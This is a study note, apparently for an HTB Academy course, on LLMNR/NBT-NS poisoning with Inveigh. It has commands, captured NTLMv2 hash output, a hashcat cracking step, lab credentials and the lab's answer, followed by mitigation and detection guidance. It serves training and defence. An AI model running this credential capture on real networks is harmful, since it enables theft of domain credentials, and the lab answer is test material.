---
tags:
  - cpts
  - active-directory
  - llmnr
  - nbt-ns
  - inveigh
  - windows
  - man-in-the-middle
date: "2026-08-14"
status: complete
difficulty: intermediate
---

# 🪟 LLMNR/NBT-NS Poisoning from Windows

> [!ABSTRACT] Overview
> LLMNR and NBT-NS poisoning attacks can also be performed from Windows hosts using **Inveigh**, a PowerShell and C# tool that functions similarly to Responder but is designed for Windows environments. This technique is particularly useful when you have compromised a Windows host, are operating from a Windows attack box, or need to blend in with native administrative tooling.

---

## 🛠️ Inveigh Tool Overview

> [!INFO] Inveigh Capabilities
> **Inveigh** is a Windows-based LLMNR/NBT-NS poisoning tool available in both PowerShell and C# versions.
> 
> **Key Features:**
> - **Multi-Protocol Support:** IPv4, IPv6, LLMNR, DNS, mDNS, NBNS, DHCPv6, ICMPv6.
> - **Service Poisoning:** HTTP, HTTPS, SMB, LDAP, WebDAV, Proxy Auth.
> - **Interactive Console:** Real-time hash viewing and management.
> - **File Output:** Automatic logging of captured credentials to disk.
> - **Stealth Options:** Various configuration options for evasion and targeted attacks.
> 
> **Tool Locations (HTB Academy):**
> - **PowerShell Version:** `C:\Tools\Inveigh.ps1` (original, no longer updated).
> - **C# Version:** `C:\Tools\Inveigh.exe` (InveighZero, actively maintained).

---

## 🔧 PowerShell Inveigh

> [!EXAMPLE] Loading and Basic Usage
> ```powershell
> # Import Inveigh PowerShell module
> Import-Module .\Inveigh.ps1
> 
> # View all available parameters
> (Get-Command Invoke-Inveigh).Parameters
> 
> # Start Inveigh with LLMNR and NBNS spoofing, console output, and file logging
> Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y
> ```

> [!QUOTE] Example Output
> ```text
> [*] Inveigh 1.506 started at 2022-02-28T19:26:30
> [+] Elevated Privilege Mode = Enabled
> [+] Primary IP Address = 172.16.5.25
> [+] Spoofer IP Address = 172.16.5.25
> [+] LLMNR Spoofer = Enabled
> [+] NBNS Spoofer For Types 00,20 = Enabled
> [+] SMB Capture = Enabled
> [+] HTTP Capture = Enabled
> [+] WPAD Response = Enabled
> [+] Console Output = Full
> [+] File Output = Enabled
> [+] Output Directory = C:\Tools
> WARNING: [!] Run Stop-Inveigh to stop
> [*] Press any key to stop console output
> ```

---

## 🚀 C# Inveigh (InveighZero)

> [!EXAMPLE] Basic Execution
> ```powershell
> # Run C# version with defaults
> .\Inveigh.exe
> ```

> [!QUOTE] C# Output Example
> ```text
> [*] Inveigh 2.0.4 [Started 2022-02-28T20:03:28 | PID 6276]
> [+] Packet Sniffer Addresses [IP 172.16.5.25 | IPv6 fe80::dcec:2831:712b:c9a3%8]
> [+] Listener Addresses [IP 0.0.0.0 | IPv6 ::]
> [+] Spoofer Options [Repeat Enabled | Local Attacks Disabled]
> [+] DNS Packet Sniffer [Type A]
> [+] LLMNR Packet Sniffer [Type A]
> [+] HTTP Listener [HTTPAuth NTLM | WPADAuth NTLM | Port 80]
> [+] WebDAV [WebDAVAuth NTLM]
> [+] LDAP Listener [Port 389]
> [+] SMB Packet Sniffer [Port 445]
> [+] File Output [C:\Tools]
> [*] Press ESC to enter/exit interactive console
> ```
> 
> **Service Status Legend:** 
> - `[+]` = Enabled by default
> - `[ ]` = Disabled by default

---

## 🖥️ Interactive Console

> [!ATTENTION] Accessing Console & Commands
> Press **ESC** while Inveigh is running to enter interactive mode.
> 
> **Key Commands:**
> - `GET CONSOLE` | Get queued console output.
> - `GET LOG` | Get log entries (add search string to filter).
> - `GET NTLMV2` | Get captured NTLMv2 hashes.
> - `GET NTLMV2UNIQUE` | Get one captured NTLMv2 hash per user (best for cracking).
> - `GET NTLMV2USERNAMES` | Get usernames and source IPs/hostnames.
> - `GET CLEARTEXT` | Get captured cleartext credentials.
> - `RESUME` | Resume real-time console output.
> - `STOP` | Stop Inveigh gracefully.

> [!EXAMPLE] Viewing Captured Hashes
> ```powershell
> # View unique NTLMv2 hashes
> GET NTLMV2UNIQUE
> 
> # View captured usernames
> GET NTLMV2USERNAMES
> ```

> [!QUOTE] Example Hash Output
> ```text
> ================================================= Unique NTLMv2 Hashes =================================================
> 
> backupagent::INLANEFREIGHT:B5013246091943D7:16A41B703C8D4F8F6AF75C47C3B50CB5:0101000000000000...
> forend::INLANEFREIGHT:32FD89BD78804B04:DFEB0C724F3ECE90E42BAF061B78BFE2:0101000000000000...
> ```

> [!QUOTE] Username Overview
> ```text
> =================================================== NTLMv2 Usernames ===================================================
> 
> IP Address                        | Host                              | Username                          | Challenge
> ========================================================================================================================
> 172.16.5.125                      | ACADEMY-EA-FILE                   | INLANEFREIGHT\backupagent       | B5013246091943D7
> 172.16.5.125                      | ACADEMY-EA-FILE                   | INLANEFREIGHT\forend            | 32FD89BD78804B04
> 172.16.5.125                      | ACADEMY-EA-FILE                   | INLANEFREIGHT\clusteragent      | 28BF08D82FA998E4
> 172.16.5.125                      | ACADEMY-EA-FILE                   | INLANEFREIGHT\wley              | 277AC2ED022DB4F7
> 172.16.5.125                      | ACADEMY-EA-FILE                   | INLANEFREIGHT\svc_qualys        | 5F9BB670D23F23ED
> ```

---

## 🔒 Remediation & Mitigations

> [!CHECK] Disabling LLMNR & NBT-NS
> **Disabling LLMNR (Group Policy):**
> 1. Navigate to: `Computer Configuration → Administrative Templates → Network → DNS Client`
> 2. Enable: **"Turn OFF Multicast Name Resolution"**
> 
> **Disabling NBT-NS (Local Configuration):**
> 1. Open **Network and Sharing Center** → **Change adapter settings**
> 2. Right-click adapter → **Properties** → **IPv4** → **Properties**
> 3. Click **Advanced** → **WINS** tab
> 4. Select **Disable NetBIOS over TCP/IP**

> [!EXAMPLE] PowerShell Script to Disable NBT-NS via Registry (GPO)
> ```powershell
> $regkey = "HKLM:SYSTEM\CurrentControlSet\services\NetBT\Parameters\Interfaces"
> Get-ChildItem $regkey | foreach { 
>     Set-ItemProperty -Path "$regkey\$($_.pschildname)" -Name NetbiosOptions -Value 2 -Verbose
> }
> ```
> *Deploy via GPO: `Computer Configuration → Windows Settings → Script (Startup/Shutdown) → Startup` (PowerShell Scripts tab).*

> [!INFO] Additional Mitigations
> - **Network Filtering:** Block LLMNR/NetBIOS traffic at the switch/router level.
> - **SMB Signing:** Enable to prevent NTLM relay attacks.
> - **NIDS/NIPS:** Deploy network intrusion detection systems to spot spoofing.
> - **Network Segmentation:** Isolate critical hosts to limit broadcast domains.

---

## 🔍 Detection

> [!INFO] Detection Methods
> **1. Honeypot Technique:** Inject LLMNR/NBT-NS requests for non-existent hosts and alert on any responses.
> **2. Network Monitoring:** Monitor traffic on ports **UDP 5355** (LLMNR) and **137** (NBT-NS).
> **3. Event Log Monitoring:** Monitor Event IDs **4697** and **7045** for new service installations.
> **4. Registry Monitoring:** Monitor `HKLM\Software\Policies\Microsoft\Windows NT\DNSClient` -> `EnableMulticast` (Value 0 = disabled).

> [!CAUTION] IOCs (Indicators of Compromise)
> - Unusual LLMNR/NBT-NS response patterns.
> - Multiple authentication failures from a single IP.
> - Unexpected SMB connections to unknown hosts.
> - Non-existent hostname resolution attempts in DNS logs.

---

## 🎯 HTB Academy Lab Walkthrough

> [!SUCCESS] Lab Question
> *"Run Inveigh and capture the NTLMv2 hash for the svc_qualys account. Crack and submit the cleartext password as the answer."*

> [!EXAMPLE] Step-by-Step Solution
> **1️⃣ Connect to Target & Start Inveigh:**
> ```bash
> xfreerdp /v:TARGET_IP /u:htb-student /p:Academy_student_AD!
> ```
> ```powershell
> cd C:\Tools
> Import-Module .\Inveigh.ps1
> Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y
> ```
> 
> **2️⃣ Wait for Hash Capture & Extract:**
> ```powershell
> # Search for svc_qualys hash in output file
> type .\Inveigh-NTLMv2.txt | Select-String -Pattern "svc_qualys"
> 
> # Copy to clipboard for transfer
> type .\Inveigh-NTLMv2.txt | Select-String -Pattern "svc_qualys" | Clip
> ```
> 
> **3️⃣ Transfer to Linux & Crack:**
> ```bash
> # Save hash to file and remove newline characters
> echo "svc_qualys::INLANEFREIGHT:F9CAC827FD6ABFBF:..." > svc_qualys_hash.txt
> perl -p -i -e 's/\R//g;' svc_qualys_hash.txt
> 
> # Crack NTLMv2 hash (mode 5600)
> hashcat -m 5600 -w 3 -O svc_qualys_hash.txt /usr/share/wordlists/rockyou.txt
> ```

> [!SUCCESS] Verified Answer
> **`security#1`**

---

## 🔑 Key Takeaways

> [!TLDR] Summary
> **Advantages of Inveigh:**
> - **Native Windows tool:** Blends with the environment, no need to upload Linux binaries.
> - **Interactive console:** Real-time hash management and filtering.
> - **Multiple protocols:** Comprehensive attack coverage (SMB, HTTP, LDAP, etc.).
> - **File logging:** Persistent hash storage for offline cracking.
> 
> **Considerations:**
> - Requires **elevated privileges** (Administrator) on Windows to bind to low ports and sniff traffic.
> - May trigger **AV/EDR detection** (especially the C# binary version).
> - **HTTP listener conflicts:** Ensure port 80/445 are not in use by IIS or SMB before starting.
> 
> **Best Practices:**
> - Use **file output** (`-FileOutput Y`) for hash persistence.
> - Combine with **BloodHound** to prioritize which captured hashes to crack first.
> - Understand **network topology** before attacking to avoid disrupting critical services.
> 
> *This attack is highly effective when LLMNR/NBT-NS protocols are enabled and demonstrates the critical importance of proper network configuration, segmentation, and monitoring in enterprise environments.*